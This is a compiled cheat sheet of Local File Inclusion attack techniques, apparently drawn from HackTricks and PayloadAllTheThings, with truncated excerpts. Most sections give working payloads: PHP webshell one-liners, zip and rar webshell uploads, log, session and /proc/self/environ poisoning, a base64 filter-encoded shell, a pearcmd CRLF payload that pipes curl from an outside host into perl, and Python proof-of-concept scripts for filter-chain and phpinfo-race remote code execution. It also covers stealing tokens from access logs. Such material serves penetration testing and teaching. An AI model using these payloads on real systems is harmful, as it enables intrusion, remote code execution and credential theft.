# File Inclusion — Tips

173 tips, payloads and methodology notes.

## **Null byte (%00)**

Bypass the append more chars at the end of the provided string (bypass of: $\_GET\['param']."php")

```
http://example.com/index.php?page=../../../etc/passwd%00
```

This is **solved since PHP 5.4**

> Source: HackTricks

---

## **Path Truncation Technique**

Path truncation is a method employed to manipulate file paths in web applications. It's often used to access restricted files by bypassing certain security measures that append additional characters to the end of file paths. The goal is to craft a file path that, once altered by the security measure, still points to the desired file. In PHP, various representations of a file path can be considered equivalent due to the nature of the file system. For instance: - `/etc/passwd`, `/etc//passwd`, `/etc/./passwd`, and `/etc/passwd/` are all treated as the same path. - When the last 6 characters are `passwd`, appending a `/` (making it `passwd/`) doesn't change the targeted file. - Similarly, if `.php` is appended to a file path (like `shellcode.php`), adding a `/.` at the end will not alter the file being accessed. The provided examples demonstrate how to utilize path truncation to access `/etc/passwd`, a common target due to its sensitive content (user account information): ``` http://example.com/index.php?page=a/../../../../../../../../../etc/passwd......[ADD MORE].... http://example.com/index.php?page=a/../../../../../../../../../etc/passwd/././.[ADD MORE]/././. ``` ``` …
```

> Source: HackTricks

---

## HTML-to-PDF SVG/IMG path traversal

Modern HTML-to-PDF engines (e.g. **TCPDF** or wrappers such as **html2pdf**) happily parse attacker-provided HTML, SVG, CSS, and font URLs, yet they run inside trusted backend networks with filesystem access. Once you can inject HTML into `$pdf->writeHTML()`/`Html2Pdf::writeHTML()`, you can often exfiltrate local files that the web server account can read. - **Fingerprint the renderer**: every generated PDF contains a `Producer` field (e.g. `TCPDF 6.8.2`). Knowing the exact build tells you which path filters exist and whether URL decoding occurs before validation. - **Inline SVG payloads**: `TCPDF::startSVGElementHandler()` reads the `xlink:href` attribute from `<image>` elements before running `urldecode()`. Embedding a malicious SVG inside a data URI makes many HTML sanitizers ignore the payload while TCPDF still parses it:

```
<img src="data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgMCAwIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxpbWFnZSB4bGluazpocmVmPSIuLi8uLi8uLi8uLi8uLi90bXAvdXNlcl9maWxlcy91c2VyXzEvcHJpdmF0ZV9pbWFnZS5wbmciIGhlaWdodD0iMTAwJSIgd2lkdGg9IjEwMCUiLz48L3N2Zz4=" />
```

TCPDF prepends `$_SERVER['DOCUMENT_ROOT']` to paths beginning with `/` and only later …

> Source: HackTricks

---

## **Linux**

**Mixing several \*nix LFI lists and adding more paths I have created this one:** Try also to change `/` for `\`\ Try also to add `../../../../../` A list that uses several techniques to find the file /etc/password (to check if the vulnerability exists) can be found [here](https://github.com/xmendez/wfuzz/blob/master/wordlist/vulns/dirTraversal-nix.txt)

> Source: HackTricks

---

## **Windows**

Merge of different wordlists: Try also to change `/` for `\`\ Try also to remove `C:/` and add `../../../../../` A list that uses several techniques to find the file /boot.ini (to check if the vulnerability exists) can be found [here](https://github.com/xmendez/wfuzz/blob/master/wordlist/vulns/dirTraversal-win.txt)

> Source: HackTricks

---

## Java List Directories

It looks like if you have a Path Traversal in Java and you **ask for a directory** instead of a file, a **listing of the directory is returned**. This won't be happening in other languages (afaik).

> Source: HackTricks

---

## Using php filters as oracle to read arbitrary files

[**In this post**](https://www.synacktiv.com/publications/php-filter-chains-file-read-from-error-based-oracle) is proposed a technique to read a local file without having the output given back from the server. This technique is based on a **boolean exfiltration of the file (char by char) using php filters** as oracle. This is because php filters can be used to make a text larger enough to make php throw an exception. In the original post you can find a detailed explanation of the technique, but here is a quick summary: - Use the codec **`UCS-4LE`** to leave leading character of the text at the begging and make the size of string increases exponentially. - This will be used to generate a **text so big when the initial letter is guessed correctly** that php will trigger an **error** - The **dechunk** filter will **remove everything if the first char is not an hexadecimal**, so we can know if the first char is hex. - This, combined with the previous one (and other filters depending on the guessed letter), will allow us to guess a letter at the beggining of the text by seeing when we do enough transformations to make it not be an hexadecimal character. Because if hex, dechunk won't …

> Source: HackTricks

---

## php://filter

PHP filters allow perform basic **modification operations on the data** before being it's read or written. There are 5 categories of filters: - [String Filters](https://www.php.net/manual/en/filters.string.php): - `string.rot13` - `string.toupper` - `string.tolower` - `string.strip_tags`: Remove tags from the data (everything between "<" and ">" chars) - Note that this filter has disappear from the modern versions of PHP - [Conversion Filters](https://www.php.net/manual/en/filters.convert.php) - `convert.base64-encode` - `convert.base64-decode` - `convert.quoted-printable-encode` - `convert.quoted-printable-decode` - `convert.iconv.*` : Transforms to a different encoding(`convert.iconv.<input_enc>.<output_enc>`) . To get the **list of all the encodings** supported run in the console: `iconv -l` > [!WARNING] > Abusing the `convert.iconv.*` conversion filter you can **generate arbitrary text**, which could be useful to write arbitrary text or make a function like include process arbitrary text. For more info check [**LFI2RCE via php filters**](lfi2rce-via-php-filters.md). - [Compression Filters](https://www.php.net/manual/en/filters.compression.php) - `zlib.deflate`: Compress the …

> Source: HackTricks

---

## zip:// and rar://

Upload a Zip or Rar file with a PHPShell inside and access it.\ In order to be able to abuse the rar protocol it **need to be specifically activated**.

```bash
echo "<pre><?php system($_GET['cmd']); ?></pre>" > payload.php; zip payload.zip payload.php; mv payload.zip shell.jpg; rm payload.php http://example.com/index.php?page=zip://shell.jpg%23payload.php # To compress with rar rar a payload.rar payload.php; mv payload.rar shell.jpg; rm payload.php http://example.com/index.php?page=rar://shell.jpg%23payload.php
```

> Source: HackTricks

---

## Arbitrary File Write via Path Traversal (Webshell RCE)

When server-side code that ingests/uploads files builds the destination path using user-controlled data (e.g., a filename or URL) without canonicalising and validating it, `..` segments and absolute paths can escape the intended directory and cause an arbitrary file write. If you can place the payload under a web-exposed directory, you usually get unauthenticated RCE by dropping a webshell. Typical exploitation workflow: - Identify a write primitive in an endpoint or background worker that accepts a path/filename and writes content to disk (e.g., message-driven ingestion, XML/JSON command handlers, ZIP extractors, etc.). - Determine web-exposed directories. Common examples: - Apache/PHP: `/var/www/html/` - Tomcat/Jetty: `<tomcat>/webapps/ROOT/` → drop `shell.jsp` - IIS: `C:\inetpub\wwwroot\` → drop `shell.aspx` - Craft a traversal path that breaks out of the intended storage directory into the webroot, and include your webshell content. - Browse to the dropped payload and execute commands. Notes: - The vulnerable service that performs the write may listen on a non-HTTP port (e.g., a JMF XML listener on TCP 4004). The main web portal (different port) will later serve your payload. …

> Source: HackTricks

---

## Preserve traversal sequences from the client

Some HTTP clients normalize or collapse `../` before the request reaches the server, breaking directory traversal payloads. Use `curl --path-as-is` to keep traversal untouched when abusing log/download endpoints that concatenate a user-controlled filename, and add `--ignore-content-length` for pseudo-files like `/proc`:

```bash
curl --path-as-is -b "session=$SESSION" \ "http://TARGET/admin/get_system_log?log_identifier=../../../../proc/self/environ" \ --ignore-content-length -s | tr '\000' '\n'
```

Tune the number of `../` segments until you escape the intended directory, then dump `/etc/passwd`, `/proc/self/cwd/app.py`, or other source/config files.

> Source: HackTricks

---

## Read access logs to harvest GET-based auth tokens (token replay)

Many apps mistakenly accept session/auth tokens via GET (e.g., AuthenticationToken, token, sid). If you have a path traversal/LFI primitive into web server logs, you can steal those tokens from access logs and replay them to fully bypass authentication. How-to: - Use the traversal/LFI to read the web server access log. Common locations: - /var/log/apache2/access.log, /var/log/httpd/access_log - /var/log/nginx/access.log - Some endpoints return file reads Base64-encoded. If so, decode locally and inspect the log lines. - Grep for GET requests that include a token parameter and capture its value, then replay it against the application entry point. Example flow (generic):

```http
GET /vuln/asset?name=..%2f..%2f..%2f..%2fvar%2flog%2fapache2%2faccess.log HTTP/1.1 Host: target
```

Decode the body if it’s Base64, then replay a captured token:

```http
GET /portalhome/?AuthenticationToken=<stolen_token> HTTP/1.1 Host: target
```

Notes: - Tokens in URLs are logged by default; never accept bearer tokens via GET in production systems. - If the app supports multiple token names, search for common keys like AuthenticationToken, token, sid, access_token. - Rotate any tokens that may have leaked …

> Source: HackTricks

---

## To Fatal Error

If you include any of the files `/usr/bin/phar`, `/usr/bin/phar7`, `/usr/bin/phar.phar7`, `/usr/bin/phar.phar`. (You need to include the same one 2 time to throw that error). **I don't know how is this useful but it might be.**\ _Even if you cause a PHP Fatal Error, PHP temporary files uploaded are deleted._ <figure><img src="../../images/image (1031).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Via /proc/self/environ

Like a log file, send the payload in the User-Agent, it will be reflected inside the /proc/self/environ file

```
GET vulnerable.php?filename=../../../proc/self/environ HTTP/1.1 User-Agent: <?=phpinfo(); ?>
```

> Source: HackTricks

---

## Via Apache/Nginx log file

If the Apache or Nginx server is **vulnerable to LFI** inside the include function you could try to access to **`/var/log/apache2/access.log` or `/var/log/nginx/access.log`**, set inside the **user agent** or inside a **GET parameter** a php shell like **`<?php system($_GET['c']); ?>`** and include that file > [!WARNING] > Note that **if you use double quotes** for the shell instead of **simple quotes**, the double quotes will be modified for the string "_**quote;**_", **PHP will throw an error** there and **nothing else will be executed**. > > Also, make sure you **write correctly the payload** or PHP will error every time it tries to load the log file and you won't have a second opportunity. This could also be done in other logs but **be careful,** the code inside the logs could be URL encoded and this could destroy the Shell. The header **authorisation "basic"** contains "user:password" in Base64 and it is decoded inside the logs. The PHPShell could be inserted inside this header.\ Other possible log paths: ```python /var/log/apache2/access.log /var/log/apache/access.log /var/log/apache2/error.log /var/log/apache/error.log /usr/local/apache/log/error_log …
```

> Source: HackTricks

---

## Via Email

**Send a mail** to a internal account (user@localhost) containing your PHP payload like `<?php echo system($_REQUEST["cmd"]); ?>` and try to include to the mail of the user with a path like **`/var/mail/<USERNAME>`** or **`/var/spool/mail/<USERNAME>`**

> Source: HackTricks

---

## Via Nginx temp file storage

If you found a **Local File Inclusion** and **Nginx** is running in front of PHP you might be able to obtain RCE with the following technique:

> Source: HackTricks

---

## Via PHP sessions

Check if the website use PHP Session (PHPSESSID)

```
Set-Cookie: PHPSESSID=i56kgbsq9rm8ndg3qbarhsbm27; path=/ Set-Cookie: user=admin; expires=Mon, 13-Aug-2018 20:21:29 GMT; path=/; httponly
```

In PHP these sessions are stored into _/var/lib/php5/sess\\_\[PHPSESSID]\_ files

```
/var/lib/php5/sess_i56kgbsq9rm8ndg3qbarhsbm27. user_ip|s:0:"";loggedin|s:0:"";lang|s:9:"en_us.php";win_lin|s:0:"";user|s:6:"admin";pass|s:6:"admin";
```

Set the cookie to `<?php system('cat /etc/passwd');?>`

```
login=1&user=<?php system("cat /etc/passwd");?>&pass=password&lang=en_us.php
```

Use the LFI to include the PHP session file

```
login=1&user=admin&pass=password&lang=/../../../../../../../../../var/lib/php5/sess_i56kgbsq9rm8ndg3qbarhsbm2
```

> Source: HackTricks

---

## Via PHP_SESSION_UPLOAD_PROGRESS

If you found a **Local File Inclusion** even if you **don't have a session** and `session.auto_start` is `Off`. If you provide the **`PHP_SESSION_UPLOAD_PROGRESS`** in **multipart POST** data, PHP will **enable the session for you**. You could abuse this to get RCE:

> Source: HackTricks

---

## Via ZIP file upload

Upload a ZIP file containing a PHP shell compressed and access:

```python
example.com/page.php?file=zip://path/to/zip/hello.zip%23rce.php
```

> Source: HackTricks

---

## Via `pearcmd.php` + URL args

As [**explained in this post**](https://www.leavesongs.com/PENETRATION/docker-php-include-getshell.html#0x06-pearcmdphp), the script `/usr/local/lib/phppearcmd.php` exists by default in php docker images. Moreover, it's possible to pass arguments to the script via the URL because it's indicated that if a URL param doesn't have an `=`, it should be used as an argument. See also [watchTowr’s write-up](https://labs.watchtowr.com/form-tools-we-need-to-talk-about-php/) and [Orange Tsai’s “Confusion Attacks”](https://blog.orange.tw/posts/2024-08-confusion-attacks-en/). The following request create a file in `/tmp/hello.php` with the content `<?=phpinfo()?>`:

```bash
GET /index.php?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=phpinfo()?>+/tmp/hello.php HTTP/1.1
```

The following abuses a CRLF vuln to get RCE (from [**here**](https://blog.orange.tw/2024/08/confusion-attacks-en.html?m=1)):

```
http://server/cgi-bin/redir.cgi?r=http:// %0d%0a Location:/ooo? %2b run-tests %2b -ui %2b $(curl${IFS}orange.tw/x|perl) %2b alltests.php %0d%0a Content-Type:proxy:unix:/run/php/php-fpm.sock|fcgi://127.0.0.1/usr/local/lib/php/pearcmd.php %0d%0a %0d%0a
```

> Source: HackTricks

---

## Via compress.zlib + `PHP_STREAM_PREFER_STUDIO` + Path Disclosure

If you found a **Local File Inclusion** and you **can exfiltrate the path** of the temp file BUT the **server** is **checking** if the **file to be included has PHP marks**, you can try to **bypass that check** with this **Race Condition**:

> Source: HackTricks

---

## Via eternal waiting and brute force

If you can abuse the LFI to **upload temporary files** and make the server **hang** the PHP execution, you could then **brute force filenames during hours** to find the temporary file:

> Source: HackTricks

---

## Via php base64 filter (using base64)

As shown in [this](https://matan-h.com/one-lfi-bypass-to-rule-them-all-using-base64) article, PHP base64 filter just ignore Non-base64.You can use that to bypass the file extension check: if you supply base64 that ends with ".php", and it would just ignore the "." and append "php" to the base64. Here is an example payload:

```url
http://example.com/index.php?page=PHP://filter/convert.base64-decode/resource=data://plain/text,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ZWNobyAnU2hlbGwgZG9uZSAhJzsgPz4+.php NOTE: the payload is "<?php system($_GET['cmd']);echo 'Shell done !'; ?>"
```

> Source: HackTricks

---

## Via php filters (no file needed)

This [**writeup** ](https://gist.github.com/loknop/b27422d355ea1fd0d90d6dbc1e278d4d)explains that you can use **php filters to generate arbitrary content** as output. Which basically means that you can **generate arbitrary php code** for the include **without needing to write** it into a file.

> Source: HackTricks

---

## Via phpinfo() (file_uploads = on)

If you found a **Local File Inclusion** and a file exposing **phpinfo()** with file_uploads = on you can get RCE:

> Source: HackTricks

---

## Via segmentation fault

**Upload** a file that will be stored as **temporary** in `/tmp`, then in the **same request,** trigger a **segmentation fault**, and then the **temporary file won't be deleted** and you can search for it.

> Source: HackTricks

---

## Via ssh

If ssh is active check which user is being used (/proc/self/status & /etc/passwd) and try to access **\<HOME>/.ssh/id_rsa**

> Source: HackTricks

---

## Via temp file uploads in Windows

If you found a **Local File Inclusion** and and the server is running in **Windows** you might get RCE:

> Source: HackTricks

---

## Via upload

If you can upload a file, just inject the shell payload in it (e.g : `<?php system($_GET['c']); ?>` ).

```
http://example.com/index.php?page=path/to/uploaded/file.png
```

In order to keep the file readable it is best to inject into the metadata of the pictures/doc/pdf

> Source: HackTricks

---

## PHP Blind Path Traversal

> [!WARNING] > This technique is relevant in cases where you **control** the **file path** of a **PHP function** that will **access a file** but you won't see the content of the file (like a simple call to **`file()`**) but the content is not shown. In [**this incredible post**](https://www.synacktiv.com/en/publications/php-filter-chains-file-read-from-error-based-oracle.html) it's explained how a blind path traversal can be abused via PHP filter to **exfiltrate the content of a file via an error oracle**. As sumary, the technique is using the **"UCS-4LE" encoding** to make the content of a file so **big** that the **PHP function opening** the file will trigger an **error**. Then, in order to leak the first char the filter **`dechunk`** is used along with other such as **base64** or **rot13** and finally the filters **convert.iconv.UCS-4.UCS-4LE** and **convert.iconv.UTF16.UTF-16BE** are used to **place other chars at the beggining and leak them**. **Functions that might be vulnerable**: `file_get_contents`, `readfile`, `finfo->file`, `getimagesize`, `md5_file`, `sha1_file`, `hash_file`, `file`, `parse_ini_file`, `copy`, `file_put_contents (only target read only with this)`, …

> Source: HackTricks

---

## Python Root element

In python in a code like this one:

```python
# file_name is controlled by a user os.path.join(os.getcwd(), "public", file_name)
```

If the user passes an **absolute path** to **`file_name`**, the **previous path is just removed**:

```python
os.path.join(os.getcwd(), "public", "/etc/passwd") '/etc/passwd'
```

It is the intended behaviour according to [the docs](https://docs.python.org/3.10/library/os.path.html#os.path.join): > If a component is an absolute path, all previous components are thrown away and joining continues from the absolute path component.

> Source: HackTricks

---

## Top 25 parameters

Here’s list of top 25 parameters that could be vulnerable to local file inclusion (LFI) vulnerabilities (from [link](https://twitter.com/trbughunters/status/1279768631845494787)):

```
?cat={payload} ?dir={payload} ?action={payload} ?board={payload} ?date={payload} ?detail={payload} ?file={payload} ?download={payload} ?path={payload} ?folder={payload} ?prefix={payload} ?include={payload} ?page={payload} ?inc={payload} ?locate={payload} ?show={payload} ?doc={payload} ?site={payload} ?type={payload} ?view={payload} ?content={payload} ?document={payload} ?layout={payload} ?mod={payload} ?conf={payload}
```

> Source: HackTricks

---

## Eternal wait technique

In this technique **we only need to control a relative path**. If we manage to upload files and make the **LFI never end**, we will have "enough time" to **brute-force uploaded files** and **find** any of the ones uploaded. **Pros of this technique**: - You just need to control a relative path inside an include - Doesn't require nginx or unexpected level of access to log files - Doesn't require a 0 day to cause a segmentation fault - Doesn't require a path disclosure The **main problems** of this technique are: - Need a specific file(s) to be present (there might be more) - The **insane** amount of potential file names: **56800235584** - If the server **isn't using digits** the total potential amount is: **19770609664** - By default **only 20 files** can be uploaded in a **single request**. - The **max number of parallel workers** of the used server. - This limit with the previous ones can make this attack last too much - **Timeout for a PHP request**. Ideally this should be eternal or should kill the PHP process without deleting the temp uploaded files, if not, this will also be a pain So, how can you **make a PHP include never end**? Just by including the file …

> Source: HackTricks

---

## Other techniques

Other techniques relies in attacking PHP protocols (you won't be able if you only control the last part of the path), disclosing the path of the file, abusing expected files, or **making PHP suffer a segmentation fault so uploaded temporary files aren't deleted**.\ This technique is **very similar to the last one but without needed to find a zero day**.

> Source: HackTricks

---

## Nginx

It looks like by default Nginx supports **512 parallel connections** at the same time (and this number can be improved).

> Source: HackTricks

---

## PHP-FPM

When the site uses **PHP-FPM** instead of an in-process Apache PHP module, the pool's request timeout may affect the technique. PHP-FPM configures **`request_terminate_timeout`** in the pool configuration, commonly under **`/etc/php/<php-version>/fpm/pool.d/www.conf`**. A value of `0` disables the timeout by default; configured values use seconds unless another unit is supplied. When a worker is forcibly killed, temporary-file cleanup behavior should be confirmed against the target PHP/FPM version rather than assumed. On deployments where forced worker termination bypasses normal end-of-request cleanup, the uploaded temporary files remain on disk. Once that behavior is confirmed in the lab or target version, repeatedly timing out upload requests can create thousands of candidate files, substantially increasing the probability of finding one through the LFI while using fewer long-lived connections. This orphaned-file condition is the acceleration mechanism; without it, ordinary request cleanup removes the temporary uploads. To **reduce the DoS impact**, suppose the attacker uses only **100 concurrent connections** and PHP-FPM's **`request_terminate_timeout`** is **30 seconds**. …

> Source: HackTricks

---

## Practical tips

* When nginx disables buffering (`proxy_request_buffering off`, `client_body_buffer_size` tuned high, or `proxy_max_temp_file_size 0`), the technique becomes much harder—so always enumerate config files and response headers to check whether buffering is still enabled. * Hanging uploads are noisy but effective. Use multiple processes to flood workers so that at least one temp file stays around long enough for your LFI brute force to catch it. * In Kubernetes or other orchestrators, privilege boundaries may look different, but the primitive is the same: find a way to drop bytes into nginx buffers, then walk `/proc` from anywhere you can issue file system reads.

> Source: HackTricks

---

## Error-based filter oracles (php_filter_chains_oracle_exploit)

- Chain a memory bomb (e.g., a dozen `convert.iconv.UTF8.UCS-4LE` passes) with `dechunk` so the first leaked base64 digit controls the outcome: if it turns hexadecimal the payload collapses silently, otherwise PHP exhausts memory and throws an error, giving you a 1-bit oracle. - Query the oracle repeatedly while iconv shuffles (`convert.iconv.UTF16.UTF16BE`, `convert.iconv.UCS-4LE.UCS-4`, etc.) rotate arbitrary base64 digits to the front, letting you read files byte by byte even when nothing is echoed. - Synacktiv's `php_filter_chains_oracle_exploit` automates the chain, keeps payloads GET-safe, and documents the PHP file primitives (file_get_contents, finfo, hash_file, getimagesize, ...) that you can abuse to pivot from LFI to credentials or staged RCE.

> Source: HackTricks

---

## Lightyear digit-set jumps & chunk pruning

- Lightyear builds alternative base64 digit sets via sequences like `convert.iconv.IBM1144.HP-ROMAN8|convert.iconv.IBM1122.IBM1026|convert.iconv.8859_1.IBM037`, turning a chosen digit into a newline; prepend one hexadecimal char, run `dechunk`, and you can jump over arbitrary chunks while keeping payloads URL-length compliant. - Instead of swapping bytes repeatedly, Lightyear chains several jumps, tracks safe chunk sizes, and closes each leak with a six-query dichotomy tree that halves the candidate digit set, so large files can be dumped via GET parameters without triggering PHP warnings. - The release ships ready-to-run Python tooling: once you control `include()`, aim it at `/etc/passwd`, PHP session stores, or config files, dump them, then fall back to the base64-prepend method above to craft RCE payloads inside `php://temp` or other write-less sinks.

> Source: HackTricks

---

## Full script

```python import requests url = "http://localhost/index.php" file_to_use = "php://temp" command = "/readflag" #<?=`$_GET[0]`;;?> base64_payload = "PD89YCRfR0VUWzBdYDs7Pz4" conversions = { 'R': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.MAC.UCS2', 'B': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UTF16.EUCTW|convert.iconv.CP1256.UCS2', 'C': 'convert.iconv.UTF8.CSISO2022KR', '8': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L6.UCS2', '9': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.ISO6937.JOHAB', 'f': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L7.SHIFTJISX0213', 's': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L3.T.61', 'z': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.L7.NAPLPS', 'U': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.CP1133.IBM932', 'P': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.857.SHIFTJISX0213', 'V': …
```

> Source: HackTricks

---

## Improvements

The previous script is limited to the base64 characters needed for that payload. Therefore, I created my own script to **bruteforce all the base64 characters**: ```php conversions = { '0': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO2022KR.UTF16|convert.iconv.UCS-2LE.UCS-2BE|convert.iconv.TCVN.UCS2|convert.iconv.1046.UCS2', '1': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.OSF1002035D.EUC-KR|convert.iconv.MAC-CYRILLIC.T.61-8BIT|convert.iconv.1046.CSIBM864|convert.iconv.OSF1002035E.UCS-4BE|convert.iconv.EBCDIC-INT1.IBM943', '2': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO6937.OSF1002011C|convert.iconv.CP1146.EUCJP-OPEN|convert.iconv.IBM1157.UTF8', '3': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO8859-7.CSISOLATIN3|convert.iconv.ISO-8859-9.CP905|convert.iconv.IBM1112.CSPC858MULTILINGUAL|convert.iconv.EBCDIC-CP-NL.ISO-10646', '4': 'convert.iconv.UTF8.UTF16LE|convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.EUCTW|convert.iconv.L4.UTF8|convert.iconv.IEC_P271.UCS2', '5': 'convert.iconv.UTF8.CSISO2022KR|convert.iconv.RUSCII.IBM275|convert.iconv.CSEBCDICFR.CP857|convert.iconv.EBCDIC-CP-WT.ISO88591', '6': …
```

> Source: HackTricks

---

## How to add also suffixes to the resulting data

[**This writeup explains**](https://www.ambionics.io/blog/wrapwrap-php-filters-suffix) how PHP filters can also add suffixes to the resulting string. This is useful when the output must follow a specific format, such as JSON, or contain PNG magic bytes.

> Source: HackTricks

---

## LFI to RCE via PHPInfo

To exploit this technique, you need all of the following: - A reachable page that prints phpinfo() output. - A Local File Inclusion (LFI) primitive you control (e.g., include/require on user input). - PHP file uploads enabled (`file_uploads = On`). When the web server routes a valid multipart POST to PHP, PHP's RFC 1867 processing creates a temporary file for each accepted upload part before the script runs. - The PHP worker must be able to write to the configured upload_tmp_dir (or default system temp directory) and your LFI must be able to include that path. Classic write-up and original PoC: - Whitepaper: LFI with PHPInfo() Assistance (B. Moore, 2011) - Original PoC script name: phpinfolfi.py (see whitepaper and mirrors) Tutorial HTB: https://www.youtube.com/watch?v=rs4zEwONzzk&t=600s Notes about the original PoC - The phpinfo() output is HTML-encoded, so the "=>" arrow often appears as "=&gt;". If you reuse legacy scripts, ensure they search for both encodings when parsing the _FILES[tmp_name] value. - You must adapt the payload (your PHP code), REQ1 (the request to the phpinfo() endpoint including padding), and LFIREQ (the request to your LFI sink). Some targets don’t need a …

> Source: HackTricks

---

## Minimal Python 3 PoC (socket-based)

The snippet below focuses on the critical parts and is easier to adapt than the legacy Python2 script. Customize HOST, PHPSCRIPT (phpinfo endpoint), LFIPATH (path to the LFI sink), and PAYLOAD. ```python #!/usr/bin/env python3 import html import re import socket import threading from urllib.parse import quote HOST = 'target.local' PORT = 80 PHPSCRIPT = '/phpinfo.php' LFIPATH = '/vuln.php?file=%s' # sprintf-style where %s will be the tmp path THREADS = 10 PAYLOAD = ( "<?php echo 'HT_RACE_OK'; " "file_put_contents('/tmp/.p.php', '<?php system($_GET[\"x\"]); ?>'); ?>\r\n" ) BOUND = '---------------------------7dbff1ded0714' PADDING = 'A' * 6000 REQ1_DATA = (f"--{BOUND}\r\n" f"Content-Disposition: form-data; name=\"f\"; filename=\"a.txt\"\r\n" f"Content-Type: text/plain\r\n\r\n{PAYLOAD}\r\n--{BOUND}--\r\n") REQ1 = (f"POST {PHPSCRIPT}?a={PADDING} HTTP/1.1\r\n" f"Host: {HOST}\r\nCookie: sid={PADDING}; o={PADDING}\r\n" f"User-Agent: {PADDING}\r\nAccept-Language: {PADDING}\r\nPragma: {PADDING}\r\n" f"Content-Type: multipart/form-data; boundary={BOUND}\r\n" f"Content-Length: {len(REQ1_DATA)}\r\n\r\n{REQ1_DATA}") pat = re.compile(r"\\[tmp_name\\]\\s*=>\\s*([^\\s<]+)") def race_once(): s1 = …
```

> Source: HackTricks

---

## Theory

- When PHP receives a multipart/form-data POST with a file field, it writes the content to a temporary file (upload_tmp_dir or the OS default) and exposes the path in $_FILES['<field>']['tmp_name']. The file is automatically removed at the end of the request unless moved/renamed. - The trick is to learn the temporary name and include it via your LFI before PHP cleans it up. phpinfo() prints $_FILES, including tmp_name. - By inflating request headers/parameters (padding) you can cause early chunks of phpinfo() output to be flushed to the client before the request finishes, so you can read tmp_name while the temp file still exists and then immediately hit the LFI with that path. In Windows the temp files are commonly under something like C:\\Windows\\Temp\\php*.tmp. In Linux/Unix they are usually in /tmp or the directory configured in upload_tmp_dir.

> Source: HackTricks

---

## Troubleshooting

- You never see tmp_name: Ensure you really POST multipart/form-data to phpinfo(). phpinfo() prints $_FILES only when an upload field was present and the page includes `INFO_VARIABLES`. If the script uses limited flags (for example `phpinfo(INFO_MODULES)`) or `enable_post_data_reading` is `Off`, `tmp_name` won’t appear. - `$_FILES` turns empty as soon as you add more body padding: You likely exceeded `post_max_size`. Remember that the multipart body size includes boundaries and extra POST fields, not only the raw payload. - The request parses but there is no usable temp file: Check `upload_max_filesize` and the upload error fields; an oversized file part can be rejected even if the overall body stayed below `post_max_size`. - `tmp_name` appears only at the very end of the response: This is usually a buffering problem, not a PHP-version problem. Large `output_buffering` values, `zlib.output_compression`, userland output handlers, or reverse-proxy/FastCGI buffering can delay the phpinfo() body until the upload request is almost done. - You only get reliable streaming in a lab, not through the real site: A CDN, WAF, or reverse proxy may be buffering the upstream response. If you have …

> Source: HackTricks

---

## What to verify in `phpinfo()` before racing

Before sending thousands of requests, extract the values that decide whether the race is realistic: - `file_uploads`: must be `On`. - `upload_tmp_dir`: if set, this is the directory your LFI must be able to include. If empty, expect the system default temp directory. - `upload_max_filesize` and `post_max_size`: the file part plus the full multipart body (payload + MIME boundaries + extra POST fields) must stay below these limits. If the file part exceeds `upload_max_filesize`, expect upload errors or an empty `tmp_name`; if `post_max_size` is exceeded, PHP leaves `$_POST` and `$_FILES` empty, so there is nothing to leak. - `max_file_uploads`: classic PoCs usually send one real payload file, but some variants add many junk file parts to bloat the response. If you exceed this limit, PHP silently drops later file parts and the upload you expect to race on may never appear in `$_FILES`. - `max_input_time`: very low values can kill slow or heavily padded uploads before you win the race. - `enable_post_data_reading`: if `Off`, PHP won’t populate `$_POST`/`$_FILES`, so phpinfo() can be reachable while `tmp_name` never appears. - `open_basedir`: if enabled, your vulnerable include path …

> Source: HackTricks

---

## LFI2RCE via Segmentation Fault

The following `php://filter` payloads caused segmentation faults in the specific PHP 7.0 and 7.2 environments used by the original challenge writeups. > [!NOTE] > These are version-specific crashes, not reliable payloads for current PHP releases. Reproduce them only in a controlled environment that matches the affected build.

```php
// PHP 7.0 include("php://filter/string.strip_tags/resource=/etc/passwd"); // PHP 7.2 include("php://filter/convert.quoted-printable-encode/resource=data://,%bfAAAAAAAAAAAAAAAAAAAAAAA%ff%ff%ff%ff%ff%ff%ff%ffAAAAAAAAAAAAAAAAAAAAAAAA");
```

For a multipart POST upload, PHP stores the file in its configured upload temporary directory, or the system temporary directory when none is configured. Unless the application moves or renames it, PHP normally deletes the temporary file at the end of the request. In the affected versions, crashing PHP during the upload can interrupt that cleanup and leave the temporary file behind. If a separate local file inclusion (LFI) vulnerability can include files from the temporary directory, an attacker can search for the generated name and include the uploaded PHP payload. The archived `easyengine/php7.0` container can …

> Source: HackTricks

---

## LFI to RCE

> LFI (Local File Inclusion) is a vulnerability that occurs when a web application includes files from the local file system, often due to insecure handling of user input. If an attacker can control the file path, they can potentially include sensitive or dangerous files such as system files (/etc/passwd), configuration files, or even malicious files that could lead to Remote Code Execution (RCE).

> Source: PayloadAllTheThings

---

## LFI to RCE via /proc/self/environ

Like a log file, send the payload in the `User-Agent` header, it will be reflected inside the `/proc/self/environ` file

```powershell
GET vulnerable.php?filename=../../../proc/self/environ HTTP/1.1 User-Agent: <?=phpinfo(); ?>
```

> Source: PayloadAllTheThings

---

